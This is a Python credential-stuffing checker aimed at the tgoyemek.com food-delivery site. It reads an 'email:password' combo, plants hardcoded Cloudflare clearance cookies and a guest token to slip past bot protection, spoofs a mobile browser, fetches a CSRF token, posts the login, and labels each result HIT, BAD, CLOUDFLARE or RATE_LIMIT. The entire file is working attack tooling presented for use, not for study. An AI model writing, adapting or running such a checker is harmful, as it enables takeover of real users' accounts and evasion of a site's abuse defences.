# -*- coding: utf-8 -*-
import sys, re, json, uuid
import requests

BASE = "https://tgoyemek.com"
CSRF_URL = f"{BASE}/api/auth/csrf"
LOGIN_URL = f"{BASE}/api/auth/login"

UA = ("Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 "
      "(KHTML, like Gecko) Chrome/158.0.0.0 Mobile Safari/537.36")

GUEST_TOKEN = "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1cm46dHJlbmR5b2w6YW5vbmlkIjoiMmM1ZDhiYzRmOTk2MTFmMWJmNTNlYTE1NjQ4ZmQzZTMiLCJyb2xlIjoiYW5vbiIsImF0d3J0bWsiOiIyYzVkOGJjMS1mOTk2LTExZjEtYmY1My1lYTE1NjQ4ZmQzZTMiLCJhcHBOYW1lIjoibGMiLCJhdWQiOiJMTjNFUzY1bkZtOHp6UUliZ3YwUWdPRTNIV2lZOGFQUSIsImV4cCI6MTk1NTI0Mzg4MCwiaXNzIjoiYXV0aC50cmVuZHlvbC5jb20iLCJuYmYiOjE3OTc0NTU4ODB9.ubTHJdNqIbGBb-6ewY2YZNTYgsIAq6TnGA6Yx409VYo"
CF_CLEARANCE = "CrXbMlsnRXTBtZ5fMyXas7m2IBLoDmIXoaJKfvAi_xVF6cHeRx99lCe8ANmRP125LEK2jlgvULdj8zTKy8in37v_KJAOWgx8aJ83ud5n25aXBO3VCV4novFCPd8Rj_8MEL13w_9AWLhMu1JVtFxcGRKQqU30Hh-FfoV7I1rr73opmIoUDoogSizl2iYl3uAOPPPObYvVTAvtfAZuOjbVhJJbrmrDNvA7Y2OMo1EbtUaAXNwEwKPrA6dhQlTrPygiW8W-w9kwNXypem-5tcCakFniqb7UEBcCTjJnVIQt4isDLqwzQVb9TQDA7xUpfRF3T-zwmgzzg_lwAVK-YguQj8T1RscOaGI9smEMjxQ3rqZ7Bi1InBDQJJR-0bMtn5AZ4ELkVBw5ZzrK-U-TwPZkEmWXdWDmw2xF9_fAfyL8yoJ1s5j1EXtqZsnwogcUUEZfhFgBbjCHdfizWkpeVzG0e52_hwIo6lo0XEjnZLt0E6577Qy7Xd-VrNUj9hscj4lIoTrejka69qBD1NiDCiGNvrtZQ-vwY4KvC6rUtev6R7olELWD_UAkG75wdCjkyKxGtcxGYWGCoXsHKPEaQ8UagoocCIqsZbvvEaZ-9nxk0GlFfcMPTqfVkuhIKA7A2mCikSANhsrDGIw-4r8BWyIJo1HzZoT_iXpwu6XO4SQ-0eMfuzfHo40Qii4FKEpO-ehbPcLdSuW6GVvkAhI1XYzJhgLXXs3ZD3ClyLvIltjOYvJJTdYpIJk-gi90Ov7X-XPD6odyBql30rS1d7GdH7POWY1nqjXi9NWincEj-w-lc_wGihRn8Nf0w9mYmPFF0dP5GVHeecfui3D7DS-4IqruRXf-eBLcn727dlLBmNlHHAeZ3LqzlzCa1eIARUN4UfN7gHG_xN1Uzm1nz1bZHd8VFRL7q7hmq-OYtt7PcNcKS7cyZfy6qCzjiFMVL6hf6pqXPGVh8LlfgHN3V062WmtHWZrNTkFMtgp2ZPRPvBYIkbmKss21h8qMRHhu4KgN_iknAlyzVw9IJByxYm0exqNwEZ_AamncGevs1_gaLhsHRuLLqIP6ykzb1cK55Ivs5QK4mJ6IOhlGROALEoj25xg-q35NjtrBK6oHNNnBn89M389hFFWlPAnDy1c4s8uGz7tVTP5nEqmXoV42lmiAmW4dREVxF1dUqM0ESmP6kVamImeIawPNhloXZhbAQnukoS44U3YHacvQY7sd1RoHtip_sAAORw"
CF_BM = "0k.FJYG9dQM2wc9ic47.9KCM1SUFzKpv66nXcwMRRm4-1797843121.3772352-1.0.1.1-ETm7jAEdnZL7TadHHHP7OeCqf6OO3iTOCAKCno9xTE.y4I4Sqm1RcOcaUsW2In7znO9zEjPgnrbHUoZdp7KxemF0fDPndhB_2PrxrKxwkA8Bcim12bLCIGaUnOg93GCA"


def make_session():
    s = requests.Session()
    s.cookies.set("guest-token", GUEST_TOKEN, domain="tgoyemek.com", path="/")
    s.cookies.set("tgo-pid", str(uuid.uuid4()), domain="tgoyemek.com", path="/")
    s.cookies.set("tgo-sid", str(uuid.uuid4()), domain="tgoyemek.com", path="/")
    s.cookies.set("tgo-lang", "tr", domain="tgoyemek.com", path="/")
    s.cookies.set("cf_clearance", CF_CLEARANCE, domain=".tgoyemek.com", path="/")
    s.cookies.set("__cf_bm", CF_BM, domain=".tgoyemek.com", path="/")
    return s


def base_headers(cookies_str, origin=False):
    h = {
        "User-Agent": UA,
        "Accept-Encoding": "gzip, deflate, br, zstd",
        "sec-ch-ua-platform": '"Android"',
        "sec-ch-ua": '"Chromium";v="158", "Not.A/Brand";v="24", "Google Chrome";v="158"',
        "sec-ch-ua-mobile": "?1",
        "sec-fetch-site": "same-origin",
        "sec-fetch-mode": "cors",
        "sec-fetch-dest": "empty",
        "referer": f"{BASE}/giris?callbackUrl=%2F",
        "accept-language": "tr-TR,tr;q=0.9,en-US;q=0.8,en;q=0.7",
        "priority": "u=1, i",
        "Cookie": cookies_str,
    }
    if origin:
        h["origin"] = BASE
        h["content-type"] = "text/plain;charset=UTF-8"
    return h


def cookie_header(s):
    return "; ".join(f"{c.name}={c.value}" for c in s.cookies)


def fetch_csrf(s):
    r = s.get(CSRF_URL, headers=base_headers(cookie_header(s)), timeout=20)
    token = s.cookies.get("tgo-csrf-token")
    if not token:
        try:
            d = r.json()
            token = d.get("csrfToken") or d.get("token")
        except Exception:
            m = re.search(r'"csrfToken"\s*:\s*"([^"]+)"', r.text)
            if m:
                token = m.group(1)
    if token:
        s.cookies.set("tgo-csrf-token", token, domain="tgoyemek.com", path="/")
    return token


def classify(resp):
    low = resp.text.lower()
    if "sms_verification" in low or "doğrulama kodunu" in low or ('"is2faactive"' in low and "true" in low):
        return "HIT"
    cookie_names = [c.name for c in resp.cookies]
    set_cookie = resp.headers.get("set-cookie", "").lower()
    if "tgo-token" in cookie_names or "tgo-token=" in set_cookie or "tgo-refresh" in cookie_names:
        return "HIT"
    for pat in (r'"token"\s*:\s*"([^"]{30,})"', r'"access_?token"\s*:\s*"([^"]{30,})"', r'"accessToken"\s*:\s*"([^"]{30,})"'):
        if re.search(pat, resp.text):
            return "HIT"
    try:
        j = resp.json()
        if isinstance(j, dict) and (j.get("token") or j.get("accessToken") or j.get("isSuccess") is True):
            return "HIT"
    except Exception:
        pass
    if ("e-posta adresiniz" in low and "hatalı" in low) or "şifreniz hatalı" in low or "invalid credentials" in low \
       or "error occurred while calling login external provider" in low or ('"errorcode"' in low and "400" in low) \
       or resp.status_code == 400:
        return "BAD"
    if resp.status_code == 403 or "cloudflare" in low or "cf-chl" in low:
        return "CLOUDFLARE"
    if resp.status_code == 429:
        return "RATE_LIMIT"
    return f"UNKNOWN({resp.status_code})"


def main():
    if len(sys.argv) < 2 or ":" not in sys.argv[1]:
        print(json.dumps({"ok": False, "error": "combo email:password"}))
        return
    email, password = sys.argv[1].split(":", 1)
    s = make_session()
    token = fetch_csrf(s)
    if not token:
        print(json.dumps({"ok": False, "error": "csrf alinamadi"}))
        return
    payload = json.dumps({"username": email, "password": password, "csrfToken": token}, separators=(",", ":"))
    headers = base_headers(cookie_header(s), origin=True)
    try:
        r = s.post(LOGIN_URL, data=payload, headers=headers, timeout=25)
    except requests.RequestException as e:
        print(json.dumps({"ok": False, "error": str(e)}))
        return
    result = classify(r)
    print(json.dumps({"ok": True, "email": email, "result": result, "http": r.status_code, "body": r.text[:400]}, ensure_ascii=False))


if __name__ == "__main__":
    main()
